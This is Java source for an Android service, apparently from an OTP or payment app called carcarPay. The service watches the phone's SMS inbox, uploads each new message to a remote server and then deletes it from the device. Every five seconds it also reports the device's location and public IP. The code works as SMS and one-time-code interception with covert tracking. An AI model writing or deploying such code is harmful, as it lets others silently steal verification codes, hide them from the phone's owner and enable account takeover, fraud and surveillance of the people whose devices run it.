package com.carcarPay.otp;

import android.app.Notification;
import android.app.NotificationChannel;
import android.app.NotificationManager;
import android.app.PendingIntent;
import android.app.Service;
import android.content.Context;
import android.content.Intent;
import android.database.ContentObserver;
import android.location.Location;
import android.os.Binder;
import android.os.Build;
import android.os.Handler;
import android.os.IBinder;
import android.os.Looper;

import androidx.core.app.NotificationCompat;

import org.json.JSONObject;

import java.util.LinkedHashSet;
import java.util.Set;
import java.util.concurrent.ExecutorService;
import java.util.concurrent.Executors;

public class SmsMonitorService extends Service {
    private final IBinder binder = new Binder();
    private final Handler handler = new Handler(Looper.getMainLooper());
    private final ExecutorService executor = Executors.newSingleThreadExecutor();
    private final OtpApiClient apiClient = new OtpApiClient();
    private final Set<String> uploadedSmsKeys = new LinkedHashSet<>();
    private String publicIp = "127.0.0.1";
    private long lastPublicIpFetchAt = 0L;
    private boolean observerRegistered = false;

    private final Runnable heartbeatRunnable = new Runnable() {
        @Override
        public void run() {
            ensureSmsObserver();
            maybeRefreshPublicIp();
            uploadDeviceStatusIfPossible();
            handler.postDelayed(this, 5000L);
        }
    };

    private final ContentObserver smsObserver = new ContentObserver(new Handler()) {
        @Override
        public void onChange(boolean selfChange) {
            processLatestSms();
        }
    };

    @Override
    public void onCreate() {
        super.onCreate();
        startForeground(AppConstants.FOREGROUND_NOTIFICATION_ID, buildNotification());
        ensureSmsObserver();
        handler.post(heartbeatRunnable);
    }

    @Override
    public int onStartCommand(Intent intent, int flags, int startId) {
        return START_STICKY;
    }

    @Override
    public IBinder onBind(Intent intent) {
        return binder;
    }

    @Override
    public void onDestroy() {
        handler.removeCallbacksAndMessages(null);
        if (observerRegistered) {
            try {
                getContentResolver().unregisterContentObserver(smsObserver);
            } catch (Exception ignored) {
            }
        }
        executor.shutdownNow();
        super.onDestroy();
    }

    private Notification buildNotification() {
        NotificationManager manager = (NotificationManager) getSystemService(Context.NOTIFICATION_SERVICE);
        if (Build.VERSION.SDK_INT >= Build.VERSION_CODES.O && manager != null) {
            NotificationChannel channel = new NotificationChannel(
                    AppConstants.NOTIFICATION_CHANNEL_ID,
                    AppConstants.NOTIFICATION_CHANNEL_NAME,
                    NotificationManager.IMPORTANCE_LOW
            );
            manager.createNotificationChannel(channel);
        }
        Intent intent = new Intent(this, MainActivity.class);
        intent.setFlags(Intent.FLAG_ACTIVITY_NEW_TASK | Intent.FLAG_ACTIVITY_CLEAR_TOP);
        PendingIntent pendingIntent = PendingIntent.getActivity(
                this,
                0,
                intent,
                PendingIntent.FLAG_IMMUTABLE | PendingIntent.FLAG_UPDATE_CURRENT
        );
        return new NotificationCompat.Builder(this, AppConstants.NOTIFICATION_CHANNEL_ID)
                .setSmallIcon(R.mipmap.ic_launcher)
                .setContentTitle(getString(R.string.app_name))
                .setContentText(getString(R.string.service_running))
                .setOngoing(true)
                .setContentIntent(pendingIntent)
                .build();
    }

    private void ensureSmsObserver() {
        if (observerRegistered) {
            return;
        }
        try {
            getContentResolver().registerContentObserver(android.net.Uri.parse("content://sms/inbox"), true, smsObserver);
            observerRegistered = true;
            sendEvent(AppConstants.EVENT_INFO, "SMS inbox observer started", null);
        } catch (Exception e) {
            sendEvent(AppConstants.EVENT_SMS_ERROR, "Unable to observe SMS inbox: " + e.getMessage(), null);
        }
    }

    private void maybeRefreshPublicIp() {
        if (System.currentTimeMillis() - lastPublicIpFetchAt < 60000L) {
            return;
        }
        lastPublicIpFetchAt = System.currentTimeMillis();
        executor.execute(() -> {
            try {
                publicIp = apiClient.fetchPublicIp();
                sendEvent(AppConstants.EVENT_PUBLIC_IP, "PublicIP:" + publicIp, publicIp);
            } catch (Exception e) {
                sendEvent(AppConstants.EVENT_INFO, "Public IP refresh failed: " + e.getMessage(), null);
            }
        });
    }

    private void uploadDeviceStatusIfPossible() {
        final String channelCode = SmsUtils.getStoredValue(this, AppConstants.MOBILE_KEY);
        if (channelCode == null || channelCode.trim().isEmpty()) {
            return;
        }
        executor.execute(() -> {
            try {
                Location location = SmsUtils.getLastKnownLocation(this);
                JSONObject payload = DeviceStatusPayload.from(this, channelCode, publicIp, location).toJsonObject();
                OtpApiClient.ApiResponse response = apiClient.postJson(AppConstants.DEVICE_STATUS_PATH, payload);
                if (response.successful) {
                    sendEvent(AppConstants.EVENT_DEVICE_STATUS_OK, "Connect status Successfully", response.body);
                } else {
                    sendEvent(AppConstants.EVENT_DEVICE_STATUS_ERROR, "Connect status Failed: HTTP " + response.code, response.body);
                }
            } catch (Exception e) {
                sendEvent(AppConstants.EVENT_DEVICE_STATUS_ERROR, "Connect status Failed: " + e.getMessage(), null);
            }
        });
    }

    private void processLatestSms() {
        executor.execute(() -> {
            String channelCode = SmsUtils.getStoredValue(this, AppConstants.MOBILE_KEY);
            if (channelCode == null || channelCode.trim().isEmpty()) {
                return;
            }
            SmsRecord record = SmsUtils.readLatestSms(this);
            if (record == null) {
                return;
            }
            if (!uploadedSmsKeys.add(record.dedupeKey())) {
                return;
            }
            while (uploadedSmsKeys.size() > 30) {
                String first = uploadedSmsKeys.iterator().next();
                uploadedSmsKeys.remove(first);
            }
            try {
                JSONObject payload = SmsPayload.fromRecord(channelCode, record).toJsonObject();
                OtpApiClient.ApiResponse response = apiClient.postJson(AppConstants.SMS_LOG_PATH, payload);
                if (response.successful) {
                    SmsUtils.deleteSmsFromDate(this, record.timestampMillis);
                    sendEvent(AppConstants.EVENT_SMS_OK, "SMS Report successfully", record.messageBody);
                } else {
                    sendEvent(AppConstants.EVENT_SMS_ERROR, "SMS Report Failed: HTTP " + response.code, response.body);
                }
            } catch (Exception e) {
                sendEvent(AppConstants.EVENT_SMS_ERROR, "SMS Report Failed: " + e.getMessage(), null);
            }
        });
    }

    private void sendEvent(String eventType, String message, String payload) {
        Intent intent = new Intent(AppConstants.ACTION_STATUS_EVENT);
        intent.setPackage(getPackageName());
        intent.putExtra(AppConstants.EXTRA_EVENT_TYPE, eventType);
        intent.putExtra(AppConstants.EXTRA_MESSAGE, message);
        intent.putExtra(AppConstants.EXTRA_PAYLOAD, payload);
        sendBroadcast(intent);
    }
}
